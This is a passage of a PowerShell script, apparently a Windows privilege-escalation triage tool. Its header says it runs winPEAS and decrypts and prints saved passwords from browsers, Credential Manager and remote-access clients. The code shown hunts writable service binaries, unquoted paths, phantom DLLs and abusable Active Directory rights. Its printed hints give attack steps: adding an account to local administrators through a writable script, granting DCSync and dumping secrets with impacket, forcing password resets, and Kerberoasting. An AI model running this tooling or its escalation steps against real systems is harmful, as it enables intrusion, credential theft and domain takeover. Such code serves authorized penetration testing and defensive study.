<#
wincheck.ps1 - Windows privilege escalation triage, then winPEAS, then a watch. One file. Written for PowerShell 2.0 and newer, tested on 5.1.

  powershell -ep bypass -File .\wincheck.ps1               triage, winPEAS in the background, 70 s watch

No option is needed: the plain run does every check, on every fixed drive. The parameters below exist for a lab harness only,
and no line of the output asks for one:
  -NoPeas  -Watch SEC  -Out DIR  -Path FOLDER,FOLDER  -Max N

Tags:  [VULN] a route to try now    [+] look at this    [k] version in a vulnerable range, patch level unknown
A [VULN] line names its type in [ ]: search those words in your notes for the how-to.
Output: the screen and the report hold the findings only. Every long list (folders, services, ports, more password lines) is in the -lists file.
winPEAS: winPEASx64.exe / winPEASany.exe / winPEAS.bat / winPEAS.ps1 next to this script (optional).
winPEAS is stopped when it writes nothing for 300 seconds. To wait longer: $env:WCQ = 900 before the run.
Its report is -winpeas.out. Its last part, the password search through all files, is stopped after 120 seconds ($env:WCS = 600 for longer).
Nothing is changed on the host: the script reads, it does not write outside -Out.
Saved passwords that the account of this shell may open are opened and printed (Credential Manager, Chromium browsers, WinSCP, VNC, FileZilla,
mRemoteNG, RDCMan, .rdp files, Outlook, CoreFTP, HeidiSQL, DBeaver, DPAPI values in files; as admin also Wi-Fi keys and IIS app pool accounts):
the report holds secrets. No found secret is tried anywhere. SAM, LSA secrets and LSASS are named with their command, never read.
#>
param([switch]$NoPeas, [int]$Watch = 70, [string]$Out = '', [string[]]$Path = @(), [int]$Max = 30)
$ErrorActionPreference = 'SilentlyContinue'
$T0 = Get-Date
$script:HI = @(); $script:NM = 0; $script:NK = 0
$SD = $env:SystemDrive; $WIN = $env:SystemRoot
$Self = $MyInvocation.MyCommand.Path
$Here = if ($Self) { Split-Path -Parent $Self } else { (Get-Location).Path }
$Full = ($ExecutionContext.SessionState.LanguageMode -eq 'FullLanguage')

# a section header. The seconds of the section before it go to the lists file (and to the summary): a slow check shows where it is
$script:SecN = ''; $script:SecT = $null; $script:SecTimes = @()
function Sec($t) {
  if ($script:SecN) { $s = [int]((Get-Date) - $script:SecT).TotalSeconds; $script:SecTimes += "$($script:SecN -replace '^(\d+)\..*$', '$1') ${s}s"; Det "(this section took $s seconds)" }
  $script:SecN = $t; $script:SecT = Get-Date
  ''; "==== $t ===="
}
# a [VULN] line names its type in brackets after the tag: the words to search for in your notes
function Hi($k, $t) { $t = "[$k] $t"; $script:HI += $t; "[VULN] $t" }
function Mid($t) { $script:NM++; "[+]  $t" }
# what this logon could not read. It is said where it matters and again in the summary: an empty section proves nothing when its source was closed
$script:NR = @()
function NotRead($what, $how) { $script:NR += "$what"; Mid "not read in this shell: $what. $how" }
# a saved secret that this run found and did not open: what it is, and the one way that opens it. The summary lists them again
$script:ND = @()
function Need($what, $how) { $t = "${what}: $how"; if ($script:ND -notcontains $t) { $script:ND += $t } }
# a WMI class, or nothing. A WinRM logon of a user without admin rights is refused every class: after the first refusal no other class is asked
$script:WmiOk = $null
function Wmi($class, $filter) {
  if ($script:WmiOk -eq $false) { return }
  $e = $null
  if ($filter) { $r = @(Get-WmiObject -Class $class -Filter $filter -ErrorAction SilentlyContinue -ErrorVariable e) } else { $r = @(Get-WmiObject -Class $class -ErrorAction SilentlyContinue -ErrorVariable e) }
  if ($r.Count) { $script:WmiOk = $true; return $r }
  if ($e -and ("$($e[0].Exception.ErrorCode)" -eq 'AccessDenied' -or $e[0].Exception -is [UnauthorizedAccessException] -or "$($e[0].Exception.HResult)" -eq '-2147217405')) { $script:WmiOk = $false }
}
function Ker($t) { $script:NK++; "[k]  $t" }
function Inf($t) { "     $t" }
function Ind($lines) { foreach ($l in @($lines)) { if ($l -ne $null -and "$l" -ne '') { "       $l" } } }
# a detail line goes to the lists file only. The mark is taken off where the lines are written (Emit)
$script:DetMark = [string][char]1
function D($lines) { foreach ($l in @($lines)) { if ($l -ne $null) { "$script:DetMark$l" } } }
function Det($t) { D "     $t" }
function DInd($lines) { D (Ind $lines) }
function Cap($lines, $n) {
  $a = @($lines); if ($a.Count -le $n) { return $a }
  $a[0..($n - 1)] + "... $($a.Count - $n) more lines"
}
function Cut($s, $n) { $s = "$s"; if ($s.Length -gt $n) { $s.Substring(0, $n) + '...' } else { $s } }
function Reg($key, $name) {
  $p = Get-ItemProperty -LiteralPath $key -Name $name -ErrorAction SilentlyContinue
  # a REG_BINARY value is returned whole: the pipeline would unroll a byte[] into object[] and -is [byte[]] would fail
  if ($p) { $v = $p.$name; if ($v -is [byte[]]) { , $v } else { $v } } else { $null }
}
# DLLs that a service loads through the PATH because the file does not exist. Row: name | service | first build | last build (0 = none) | when it is loaded. Same table as Invoke-HijackableDllsCheck of PrivescCheck
$PhantomDll = @(
  'cdpsgshims.dll|CDPSvc|10240|0|at service start (boot)',
  'WptsExtensions.dll|Schedule|10240|0|at service start (boot)',
  'windowsperformancerecordercontrol.dll|DiagTrack|7600|9600|at service start or stop (boot)',
  'diagtrack_win.dll|DiagTrack|7600|9600|at service start (boot)',
  'wlbsctrl.dll|IKEEXT|6000|9200|at service start (boot, or sc.exe start IKEEXT when it is stopped)',
  'wlanhlp.dll|NetMan|7600|7601|when any user lists the network connections, no reboot (starting NetMan alone loads nothing): powershell -c "(New-Object -ComObject Shell.Application).Namespace(''::{7007ACC7-3202-11D1-AAD2-00805FC1270E}'').Items()"',
  'wlanapi.dll|NetMan|9200|0|when any user lists the network connections, no reboot (starting NetMan alone loads nothing): powershell -c "(New-Object -ComObject Shell.Application).Namespace(''::{7007ACC7-3202-11D1-AAD2-00805FC1270E}'').Items()"'
)
# lab results for a row of the table above: name | build | edition (Server or Client) | loads or no load. Only these count as proof, the build range is a lead
$PhantomTested = @(
  'WptsExtensions.dll|26100|Server|loads',
  'wlanapi.dll|9600|Server|loads',
  'cdpsgshims.dll|26100|Server|no load'
)
function PhantomFor($build) { foreach ($r in $PhantomDll) { $a = $r.Split('|'); if ($build -ge [int]$a[2] -and ($a[3] -eq '0' -or $build -le [int]$a[3])) { $r } } }
# PowerShell 2 (Windows 7, Server 2008 R2) has no -LiteralPath on Get-Acl and Select-String. There Select-String gets -Path with the wildcard characters escaped, and the ACL is read from the file object
$PS2 = ($PSVersionTable.PSVersion.Major -lt 3)
# the same as WildcardPattern.Escape, without a .NET call (ConstrainedLanguage)
function Esc($p) { "$p" -replace '([\[\]*?])', '`$1' }
# the lines of one file that match a pattern (or patterns). -Quiet gives true or false only
# a line that wincheck itself printed (a saved report or screen copy of an earlier run, under any file name) is never a finding
$WCOUT = '^(\[VULN\] |\[\+\]  |\[k\]  )'
# a whole file that starts with the wincheck banner is a saved report or screen copy: its indented detail lines carry no tag
$script:WcFile = @{}
function IsWcOut($p) {
  $k = "$p".ToLower(); if ($script:WcFile.ContainsKey($k)) { return $script:WcFile[$k] }
  $h = "$(@(Get-Content -LiteralPath $p -TotalCount 1 -ErrorAction SilentlyContinue))"
  $r = $h -match '^\W*wincheck  \d{4}-\d\d-\d\d \d\d:\d\d  user '; $script:WcFile[$k] = $r; $r
}
function Sel($p, $pat, [switch]$Quiet) {
  if (IsWcOut $p) { if ($Quiet) { return $false } else { return } }
  if ($PS2) { $q = Esc $p; if ($Quiet) { Select-String -Path $q -Pattern $pat -Quiet } else { Select-String -Path $q -Pattern $pat | Where-Object { $_.Line -notmatch $WCOUT } } }
  elseif ($Quiet) { Select-String -LiteralPath $p -Pattern $pat -Quiet }
  else { Select-String -LiteralPath $p -Pattern $pat | Where-Object { $_.Line -notmatch $WCOUT } }
}

# ---- who am I: the names and SIDs my token holds. A group marked "deny only" does not count (an admin behind UAC) ----
$script:Me = @{}; $script:Groups = @(); $script:Sids = @()
$WhoExe = "$WIN\System32\whoami.exe"
$uline = @(& $WhoExe /user /fo csv /nh 2>$null | ConvertFrom-Csv -Header n, s)
$MyName = if ($uline.Count) { $uline[0].n } else { "$env:USERDOMAIN\$env:USERNAME" }
$MySid = if ($uline.Count) { $uline[0].s } else { '' }
$script:Me[$MyName.ToLower()] = 1; if ($MySid) { $script:Me[$MySid.ToLower()] = 1; $script:Sids += $MySid }
$IL = 'unknown'; $AdminFull = $false; $AdminSplit = $false
foreach ($g in @(& $WhoExe /groups /fo csv /nh 2>$null | ConvertFrom-Csv -Header n, t, s, a)) {
  if ($g.s -like 'S-1-16-*') {
    $r = [int]($g.s.Split('-')[-1])
    $IL = if ($r -ge 16384) { 'System' } elseif ($r -ge 12288) { 'High' } elseif ($r -ge 8192) { 'Medium' } else { 'Low' }
    continue
  }
  if ($g.a -match 'deny') { if ($g.s -eq 'S-1-5-32-544') { $AdminSplit = $true }; continue }
  if ($g.s -eq 'S-1-5-32-544') { $AdminFull = $true }
  $script:Me[$g.n.ToLower()] = 1; $script:Me[$g.s.ToLower()] = 1; $script:Groups += $g.n; $script:Sids += $g.s
}
# whoami /groups leaves out the primary group of the account (Domain Users for a domain account): a right given to Domain Users
# was missed everywhere (file, service, registry key, directory object, certificate template). The token names it. ConstrainedLanguage
# allows no call on the token: there the SID is the account SID with the RID 513, and the name is taken from the domain of the account
$pgl = @()
if ($Full) {
  try {
    foreach ($x in [Security.Principal.WindowsIdentity]::GetCurrent().Groups) {
      $xs = "$($x.Value)"; if ($script:Sids -contains $xs) { continue }
      $xn = ''; try { $xn = "$($x.Translate([Security.Principal.NTAccount]))" } catch { $xn = '' }
      $pgl += "$xs|$xn"
    }
  } catch { }
} elseif ("$MySid" -match '^(S-1-5-21-\d+-\d+-\d+)-\d+$') {
  $pgs = "$($matches[1])-513"
  if ("$env:USERDOMAIN" -and "$env:USERDOMAIN".ToLower() -ne "$env:COMPUTERNAME".ToLower() -and $script:Sids -notcontains $pgs) { $pgl += "$pgs|$env:USERDOMAIN\Domain Users" }
}
foreach ($x in $pgl) {
  $xa = "$x".Split('|'); if ($xa[1] -match '\\None$') { continue }
  $script:Sids += $xa[0]; $script:Me[$xa[0].ToLower()] = 1
  if ($xa[1]) { $script:Me[$xa[1].ToLower()] = 1; $script:Groups += $xa[1] }
}
if ($MySid -eq 'S-1-5-18') { $AdminFull = $true; $IL = 'System' }
$Privs = @{}
foreach ($p in @(& $WhoExe /priv /fo csv /nh 2>$null | ConvertFrom-Csv -Header n, d, s)) { if ($p.n -like 'Se*') { $Privs[$p.n] = $p.s } }
function HasGroup($rx) { foreach ($g in $script:Groups) { if ($g -match $rx) { return $true } }; foreach ($s in $script:Sids) { if ($s -match $rx) { return $true } }; $false }

# ---- access checks. An ACL is read, nothing is written. Result: the name that gives the right, or $null ----
# bits: 2 = write data / create files / set value, 0x40000 = change the ACL, 0x80000 = take ownership, generic write and all
$WMASK = 2 -bor 0x40000 -bor 0x80000 -bor 0x40000000 -bor 0x10000000
# a second argument asks for other bits instead (4 = append data / create a subfolder / create a subkey)
function AclWrite($path, $mask) {
  # Get-Item -LiteralPath finds a registry key too, and GetAccessControl reads its ACL. A refused read counts as "no right"
  if (-not $mask) { $mask = $WMASK }
  $acl = $null
  try {
    # literal always: a key name may hold * (HKLM:\SOFTWARE\Classes\*), and -Path would read every key it matches
    # ConstrainedLanguage allows no method call on a registry key: Get-Acl reads the same ACL there. Get-Acl -LiteralPath does not
    # find a registry key (it looks for the provider path as a drive path), so the key goes to -Path with its wildcard characters escaped.
    # A key whose name holds a wildcard character (HKLM:\SOFTWARE\Classes\*) is left out there: the registry provider walks every
    # key of the parent to match an escaped *, which takes minutes (measured: 4 minutes on Server 2025)
    if (-not $Full) { if ("$path" -match '^(HK(LM|CU|CR|U):|Registry::)') { if ("$path" -match '[\[\]*?]') { return $null }; $acl = Get-Acl -Path (Esc $path) -ErrorAction SilentlyContinue } else { $acl = Get-Acl -LiteralPath $path -ErrorAction SilentlyContinue } }
    elseif ("$path" -match '^(HK(LM|CU|CR|U):|Registry::)') { $acl = (Get-Item -LiteralPath $path -Force).GetAccessControl() }
    elseif ($PS2) { $acl = (Get-Item -LiteralPath $path -Force).GetAccessControl() }
    else { $acl = Get-Acl -LiteralPath $path -ErrorAction SilentlyContinue }
  } catch { $acl = $null }
  if (-not $acl) { return $null }
  if ($acl.Owner -and -not $AdminFull -and $script:Me.ContainsKey($acl.Owner.ToLower())) { return 'you own it' }
  $hit = $null
  foreach ($a in $acl.Access) {
    $who = "$($a.IdentityReference)".ToLower()
    if (-not $script:Me.ContainsKey($who)) { continue }
    if (([int]$a.PropagationFlags) -band 2) { continue }
    $r = 0; if ($a.FileSystemRights -ne $null) { $r = [int]$a.FileSystemRights } elseif ($a.RegistryRights -ne $null) { $r = [int]$a.RegistryRights }
    if (-not ($r -band $mask)) { continue }
    if ("$($a.AccessControlType)" -eq 'Deny') { return $null }
    if (-not $hit) { $hit = "$($a.IdentityReference)" }
  }
  $hit
}
# RunCapped EXE ARGS SECONDS: runs a program that only reads, with its output in a file of the -Out folder, and stops it at the limit.
# Returns its output lines, or $null when it was stopped or could not run (no -Out folder). The file is removed after
function RunCapped($exe, $argl, $secs) {
  if (-not $OutDir) { return $null }
  $o = "$OutDir\wc-$PID-cap.tmp"; $p = $null
  try { $p = Start-Process -FilePath $exe -ArgumentList $argl -RedirectStandardOutput $o -WindowStyle Hidden -PassThru } catch { $p = $null }
  if (-not $p) { return $null }
  if ($Full) {
    $done = $p.WaitForExit($secs * 1000)
    if (-not $done) { try { $p.Kill() } catch { }; $null = $p.WaitForExit(3000) }
  } else {
    # ConstrainedLanguage: no method call on a process object, the cmdlets do the same
    Wait-Process -Id $p.Id -Timeout $secs -ErrorAction SilentlyContinue
    $done = -not (Get-Process -Id $p.Id -ErrorAction SilentlyContinue)
    if (-not $done) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; Start-Sleep -Milliseconds 500 }
  }
  $r = $null; if ($done) { $r = @(Get-Content -LiteralPath $o) }
  Remove-Item -LiteralPath $o -Force -ErrorAction SilentlyContinue
  if ($done) { , $r } else { $null }
}
# CanWrite PATH: a file or folder you can change, or a missing file in a folder where you can create it
$script:AclCache = @{}
function CanWrite($path) {
  if (-not $path) { return $null }
  $k = $path.ToLower(); if ($script:AclCache.ContainsKey($k)) { return $script:AclCache[$k] }
  $res = $null
  try {
    if (Test-Path -LiteralPath $path) { $w = AclWrite $path; if ($w) { $res = $w } }
    else {
      $d = Split-Path -Parent $path
      while ($d -and -not (Test-Path -LiteralPath $d)) { $d = Split-Path -Parent $d }
      if ($d) { $w = AclWrite $d; if ($w) { $res = if ($w -eq 'you own it') { "the file is missing and you own the folder $d" } else { "the file is missing and $w can create it in $d" } } }
    }
  } catch { $res = $null }
  $script:AclCache[$k] = $res; $res
}
# the folder of a program: a writable folder lets you plant a DLL next to it, or swap the file by rename
function CanWriteDir($file) { $r = $null; try { $d = Split-Path -Parent $file; if ($d -and (Test-Path -LiteralPath $d)) { $r = AclWrite $d } } catch { $r = $null }; $r }

# ---- command lines: expand variables, find the program, find every other path inside ----
function Expand($s) {
  $s = "$s" -replace '^\\\?\?\\', '' -replace '^\\SystemRoot\\', "$WIN\" -replace '(?i)^system32\\', "$WIN\System32\"
  foreach ($m in [regex]::Matches($s, '%([A-Za-z0-9_()]+)%')) {
    $v = (Get-Item "env:$($m.Groups[1].Value)" -ErrorAction SilentlyContinue).Value
    if ($v) { $s = $s.Replace($m.Value, $v) }
  }
  $s
}
$EXT = 'exe|bat|cmd|ps1|psm1|vbs|vbe|js|wsf|com|dll|msi|py|pl|rb|jar|war|php|sh|hta|scr|cpl|lnk|xml|ini|config|conf|cfg|txt|json|yml|yaml'
# the program a command line starts: "C:\a b\c.exe" args  or  C:\a b\c.exe args
function ExeOf($cmd) {
  $c = (Expand $cmd).Trim()
  if ($c -match '^"([^"]+)"') { return $matches[1] }
  if ($c -match "(?i)^([a-z]:\\.+?\.(?:$EXT))(?:\s|$)") { return $matches[1] }
  if ($c -match '^(\S+)') { return $matches[1] }
  $null
}
# every absolute path named in a command line
function PathsOf($cmd) {
  $c = (Expand $cmd) -replace '\\"', '"'; $out = @()
  foreach ($m in [regex]::Matches($c, '"([A-Za-z]:\\[^"]+)"')) { $out += $m.Groups[1].Value }
  $c2 = [regex]::Replace($c, '"[^"]*"', ' ')
  foreach ($m in [regex]::Matches($c2, "(?i)[a-z]:\\[^\s,;=<>|*?]+")) { $out += $m.Value.TrimEnd('.', ')', "'") }
  $e = ExeOf $cmd; if ($e -and $e -match '^[A-Za-z]:\\') { $out += $e }
  $seen = @{}; foreach ($p in $out) { $k = $p.ToLower(); if (-not $seen.ContainsKey($k)) { $seen[$k] = 1; $p } }
}
$WINRX = '(?i)^[a-z]:\\windows\\'
# Pin CMD LABEL: say which path in the command line you can change
# [VULN] only for the program or a script it runs. A config file or folder named on the command line is a [+]. A log or data file is not a route
$PROGX = '(?i)\.(exe|dll|bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|py|pl|rb|jar|war|php|sh|hta|msi|scr|cpl|com|sys)$'
$DATAX = '(?i)\.(log|txt|tmp|out|err|pid|etl|csv|dat|db|bak|dmp|trc|evtx|png|jpe?g|ico|html?|pdf)$'
# every program that another account surely runs (a service, a task of another account, a process of another account): path -> label.
# Section 11 uses it to say which writable folder holds such a program
$script:RunBy = @{}
# a script needs no payload: one line in it makes an account you already hold a local admin at its next run
function ScriptHint($p) { if ("$p" -match '(?i)\.(bat|cmd|ps1)$') { ': no payload is needed, put the line net localgroup administrators <account you hold> /add in it and wait for its next run (keep a copy of the file)' } else { '' } }
# the type of a finding of Pin or Unquoted: the label says what runs the program
function PinKind($label) {
  if ($label -match ', recovery command') { 'Service recovery command' }
  elseif ($label -match ', ServiceDll') { 'Writable service DLL' }
  elseif ($label -match '^service ') { 'Writable service binary' }
  elseif ($label -match '^task .*COM handler') { 'Task COM handler DLL' }
  elseif ($label -match '^task ') { 'Writable task program' }
  elseif ($label -match '^(process |the program that )') { 'Writable program of another account' }
  elseif ($label -match '^Group Policy ') { 'Writable Group Policy script' }
  else { 'Writable autorun program' }
}
function UnqKind($label) { if ($label -match '^service ') { 'Unquoted service path' } else { 'Unquoted autorun path' } }
function Pin($cmd, $label, $sure) {
  $exe = ExeOf $cmd
  if ($sure -and $exe) { $script:RunBy[$exe.ToLower()] = $label }
  foreach ($p in @(PathsOf $cmd)) {
    if ($p -match '(?i)\\(cmd|powershell|pwsh|cscript|wscript|rundll32|regsvr32|msiexec|schtasks|conhost|svchost)\.exe$') { continue }
    $prog = ($p -eq $exe -or $p -match $PROGX)
    if (-not $prog -and $p -match $DATAX) { continue }
    $w = CanWrite $p
    if ($w) {
      if (-not $prog) { Mid "${label}: its command line names $p, which you can change ($w): look at what the program reads from there" }
      elseif ($sure) { Hi (PinKind $label) "${label}: you can change $p ($w)$(ScriptHint $p)" } else { Mid "${label}: you can change $p ($w)$(ScriptHint $p)" }
      continue
    }
    if ($prog -and $p -notmatch $WINRX) {
      $w = CanWriteDir $p
      if ($w) { Mid "${label}: you can create files in the folder of $p ($w): a DLL that the program loads from its own folder runs with it" }
      elseif ($p -match '(?i)\.exe$' -and (Test-Path -LiteralPath "$p.config")) {
        $w = CanWrite "$p.config"
        if ($w) { Mid "${label}: you can change $p.config ($w): a .NET program loads the assembly that its config file names (AppDomainManager)" }
      }
    }
  }
}
# the program or DLL that a COM class runs: InprocServer32 (a DLL loaded into the caller), else LocalServer32 (a program)
function ClsidServer($id) {
  foreach ($r in 'SOFTWARE\Classes\CLSID', 'SOFTWARE\WOW6432Node\Classes\CLSID') {
    foreach ($sv in 'InprocServer32', 'LocalServer32') {
      if ($Full) { $k = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey("$r\$id\$sv"); if (-not $k) { continue }; $v = "$($k.GetValue(''))"; $k.Close() }
      else { $v = "$((Get-ItemProperty -LiteralPath "HKLM:\$r\$id\$sv" -ErrorAction SilentlyContinue).'(default)')" }
      if ($v) { $e = ExeOf $v; if ($e) { return $e } }
    }
  }
  $null
}
# an unquoted path with a space: Windows tries C:\Program.exe, C:\Program Files\My.exe, ... The route exists only where you can create that file
function Unquoted($cmd, $label) {
  $c = (Expand $cmd).Trim()
  if ($c.StartsWith('"') -or $c -notmatch "(?i)^([a-z]:\\.+?\.exe)(?:\s|$)") { return }
  $exe = $matches[1]; if ($exe -notmatch ' ') { return }
  $parts = $exe.Split(' '); $acc = ''
  for ($i = 0; $i -lt $parts.Count - 1; $i++) {
    $acc = if ($i -eq 0) { $parts[0] } else { "$acc $($parts[$i])" }
    $d = Split-Path -Parent $acc
    if ($d -and (Test-Path -LiteralPath $d)) {
      $w = AclWrite $d
      if ($w) { Hi (UnqKind $label) "${label}: unquoted path $exe and you can create $acc.exe ($w)"; return }
    }
  }
  Det "${label}: unquoted path $exe, but you cannot create a file on its way"
}

# ---- helpers of the checks that read more places (other profiles, documents, the directory). Every one of them only reads ----
# a secret on a command line: the arguments of a task, the parameters a service wrapper keeps in the registry
$ARGSECRX = '(?i)(\s--?p(ass(word)?)?[ =:]\s*[^-\s/]\S{2,}|password[=:]\S|pwd[=:]\S|/pass(word)?[=:]\S|/user:\S+\s+\S|\s-pw\s+\S|/rp\s+\S|token[=:]\S|secret[=:]\S)'
# the network shares a shortcut (.lnk) points at. The file holds the path as ASCII and as UTF-16 (a zero byte after every character):
# one regex reads both, on the bytes taken as characters
function LnkUnc($bytes) {
  if (-not $bytes -or @($bytes).Count -lt 76) { return @() }
  $s = -join [char[]][byte[]]@($bytes)
  $seen = @{}
  foreach ($m in [regex]::Matches($s, '\\\\[A-Za-z0-9][A-Za-z0-9._-]{0,62}\\[A-Za-z0-9$][A-Za-z0-9$ ._-]{0,79}|(?:\\\0){2}(?:[A-Za-z0-9._-]\0){1,63}\\\0(?:[A-Za-z0-9$ ._-]\0){1,80}')) {
    $u = ($m.Value -replace '\0', '').TrimEnd(' ', '.'); $k = $u.ToLower()
    if (-not $seen.ContainsKey($k)) { $seen[$k] = 1; $u }
  }
}
# a document or archive that asks for a password, told from its first bytes: a zip whose first entry has the encryption bit,
# a new Office file that is an OLE container and not a zip (an encrypted one is), a PDF with an /Encrypt entry. '' = not locked, or not told this way
function LockKind($p) {
  $h = @(Get-Content -LiteralPath $p -Encoding Byte -TotalCount 8 -ErrorAction SilentlyContinue)
  if ($h.Count -lt 8) { return '' }
  $ole = ($h[0] -eq 0xD0 -and $h[1] -eq 0xCF -and $h[2] -eq 0x11 -and $h[3] -eq 0xE0)
  if ("$p" -match '(?i)\.(docx|xlsx|pptx|docm|xlsm|pptm)$') { if ($ole) { return 'office' } else { return '' } }
  if ($h[0] -eq 0x50 -and $h[1] -eq 0x4B -and $h[2] -eq 3 -and $h[3] -eq 4) { if ($h[6] -band 1) { return 'zip' } else { return '' } }
  if ($h[0] -eq 0x25 -and $h[1] -eq 0x50 -and $h[2] -eq 0x44 -and $h[3] -eq 0x46) { if (Sel $p '/Encrypt\b' -Quiet) { return 'pdf' } }
  ''
}
# the accounts of the logon sessions that klist sessions lists: "[0] Session 1 0:0x3e7 CORP\bob Kerberos:Interactive".
# The account is the token with a backslash; machine accounts and the window manager accounts are left out
function SessAccts($lines) {
  $seen = @{}
  foreach ($l in @($lines)) {
    if ("$l" -notmatch '^\s*\[\d+\]\s+\S+\s+\d+\s+\S+\s+(\S+\\\S+)\s+(\S+)') { continue }
    $a = $matches[1]; $how = $matches[2]
    if ($a -match '(?i)\$$|^(Window Manager|Font Driver Host|NT AUTHORITY|NT SERVICE|IIS APPPOOL|NT VIRTUAL MACHINE)\\') { continue }
    $k = $a.ToLower(); if (-not $seen.ContainsKey($k)) { $seen[$k] = 1; "$a ($how)" }
  }
}
# the names in the DNS cache, from ipconfig /displaydns: a name is the line above a line of dashes (the same in every display language)
function DnsNames($lines) {
  $a = @($lines); $seen = @{}
  for ($i = 1; $i -lt $a.Count; $i++) {
    if ("$($a[$i])" -notmatch '^\s+-{10,}\s*$') { continue }
    $n = "$($a[$i - 1])".Trim().ToLower()
    if (-not $n -or $n -match '\s' -or $n -match '(?i)\.(in-addr|ip6)\.arpa$|^localhost$' -or $seen.ContainsKey($n)) { continue }
    $seen[$n] = 1; $n
  }
}
# the rights of one allow ACE of a directory object that are a route, as names. GUID = the object type of an object ACE ('' = the whole object)
$ADGUID = @{
  'bf9679c0-0de6-11d0-a285-00aa003049e2' = 'member'; 'bc0ac240-79a9-11d0-9020-00c04fc2d4cf' = 'member'
  'f3a64788-5306-11d1-a9c5-0000f80367c1' = 'servicePrincipalName'; '5b47d60f-6090-40b2-9f37-2a4de88f3063' = 'msDS-KeyCredentialLink'
  '3f78c3e5-f79a-46bd-a0b8-9d18116ddc79' = 'msDS-AllowedToActOnBehalfOfOtherIdentity'; 'bf9679a8-0de6-11d0-a285-00aa003049e2' = 'scriptPath'
  'bf967a68-0de6-11d0-a285-00aa003049e2' = 'userAccountControl'; '4c164200-20c0-11d0-a768-00aa006e0529' = 'the account restrictions'
  'f30e3bbe-9ff0-11d1-b603-0000f80367c1' = 'gPLink'; '888eedd6-ce04-df40-b462-b8a50e41ba38' = 'msDS-GroupMSAMembership'
}
function AdRights($mask, $guid) {
  $m = [int64]$mask; $g = "$guid".ToLower(); if ($g -eq '00000000-0000-0000-0000-000000000000') { $g = '' }
  if (-not $g -and ((($m -band 0xF01FF) -eq 0xF01FF) -or ($m -band 0x10000000))) { return @('GenericAll') }
  $o = @()
  if ($m -band 0x40000) { $o += 'WriteDacl' }
  if ($m -band 0x80000) { $o += 'WriteOwner' }
  if (($m -band 0x40000000) -or (($m -band 0x20) -and -not $g)) { $o += 'GenericWrite' }
  elseif (($m -band 0x20) -and $ADGUID.ContainsKey($g)) { $o += "WriteProperty $($ADGUID[$g])" }
  if ($m -band 0x100) {
    if (-not $g) { $o += 'AllExtendedRights' }
    elseif ($g -eq '00299570-246d-11d0-a768-00aa006e0529') { $o += 'ForceChangePassword' }
    elseif ($g -eq '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2') { $o += 'DS-Replication-Get-Changes' }
    elseif ($g -eq '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2') { $o += 'DS-Replication-Get-Changes-All' }
    elseif ($g -eq '0e10c968-78fb-11d2-90d4-00c04f79dc55') { $o += 'Enroll' }
    elseif ($g -eq 'a05b8cc2-17bc-4802-a710-e7c15ab866a2') { $o += 'AutoEnroll' }
  }
  if (($m -band 8) -and -not ($m -band 0x20) -and (-not $g -or $g -eq 'bf9679c0-0de6-11d0-a285-00aa003049e2')) { $o += 'AddSelf' }
  $o
}
# the allow ACEs of a security descriptor (bytes) that apply to the object itself, one string each: SID|access mask|object type|owner mark
function Aces($bytes) {
  $o = @()
  try {
    $rsd = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList ([byte[]]$bytes), 0
    foreach ($a in $rsd.DiscretionaryAcl) {
      if ("$($a.AceQualifier)" -ne 'AccessAllowed' -or (([int]$a.AceFlags) -band 8)) { continue }
      $g = ''; if ($a -is [Security.AccessControl.ObjectAce] -and (([int]$a.ObjectAceFlags) -band 1)) { $g = "$($a.ObjectAceType)" }
      $o += "$($a.SecurityIdentifier)|$([int]$a.AccessMask)|$g|"
    }
    # the owner of an object may always change its ACL: listed as one more entry, marked
    if ($rsd.Owner) { $o += "$($rsd.Owner)|262144||owner" }
  } catch { }
  $o
}
# the pattern of a domain account name in a line of text: NETBIOS\name (one or two backslashes) or name@dns.domain. $null without a domain
function DomRx($names, $dns) {
  $nb = @($names | Where-Object { $_ } | ForEach-Object { [regex]::Escape("$_") })
  if (-not $dns -or -not $nb.Count) { return $null }
  '(?i)(?<![\w\\.-])(?:' + ($nb -join '|') + ')\\{1,2}([a-z0-9][\w.$-]{1,30})|(?<![\w.-])([a-z0-9][\w.-]{1,30})@' + [regex]::Escape("$dns") + '(?![\w.-])'
}
function DomAccts($line, $rx) {
  foreach ($m in [regex]::Matches("$line", $rx)) {
    $da = if ($m.Groups[1].Value) { $m.Groups[1].Value } else { $m.Groups[2].Value }
    $da = $da.TrimEnd('.').ToLower(); if ($da -and $da -notmatch '^(domain|enterprise|schema)$') { $da }
  }
}
# a value that is base64 of readable text, decoded: '' when it is not
function B64Text($v) {
  $s = "$v".Trim(); if ($s.Length -lt 8 -or ($s.Length % 4) -or $s -notmatch '^[A-Za-z0-9+/]+=*$') { return '' }
  try { $b = [Convert]::FromBase64String($s) } catch { return '' }
  if (-not $b.Length) { return '' }
  foreach ($c in $b) { if ($c -lt 32 -or $c -gt 126) { return '' } }
  -join ($b | ForEach-Object { [char]$_ })
}
# what a right over a directory object gives, by the class of the object: short words, and the tool that does it
function AdGives($class, $rights) {
  $r = "$($rights -join ', ')"; $o = @()
  $full = ($r -match 'GenericAll'); $gw = ($full -or $r -match 'GenericWrite')
  if ($r -match 'WriteOwner' -and -not $full) { $o += 'make yourself the owner (impacket-owneredit), then grant yourself full control (impacket-dacledit)' }
  elseif ($r -match 'WriteDacl|Owner' -and -not $full) { $o += $(if ($class -eq 'domain') { 'grant yourself DCSync (impacket-dacledit -rights DCSync), then impacket-secretsdump -just-dc' } else { 'grant yourself full control (impacket-dacledit), then the lines of GenericAll' }) }
  switch ($class) {
    'user' {
      if ($full -or $r -match 'ForceChangePassword|AllExtendedRights') { $o += 'set a new password (bloodyad set password; the old one is lost)' }
      if ($gw -or $r -match 'servicePrincipalName') { $o += 'give it an SPN and crack the ticket (targetedKerberoast.py)' }
      if ($gw -or $r -match 'KeyCredentialLink') { $o += 'add a key and get its NT hash (certipy-ad shadow auto)' }
      if ($gw -or $r -match 'userAccountControl|account restrictions') { $o += 'switch pre-authentication off and AS-REP roast it' }
      if ($gw -or $r -match 'scriptPath') { $o += 'set a logon script (scriptPath)' }
    }
    'group' { if ($gw -or $r -match 'member|AddSelf') { $o += 'add yourself to the group (bloodyad add groupMember), then log on again' } }
    'computer' {
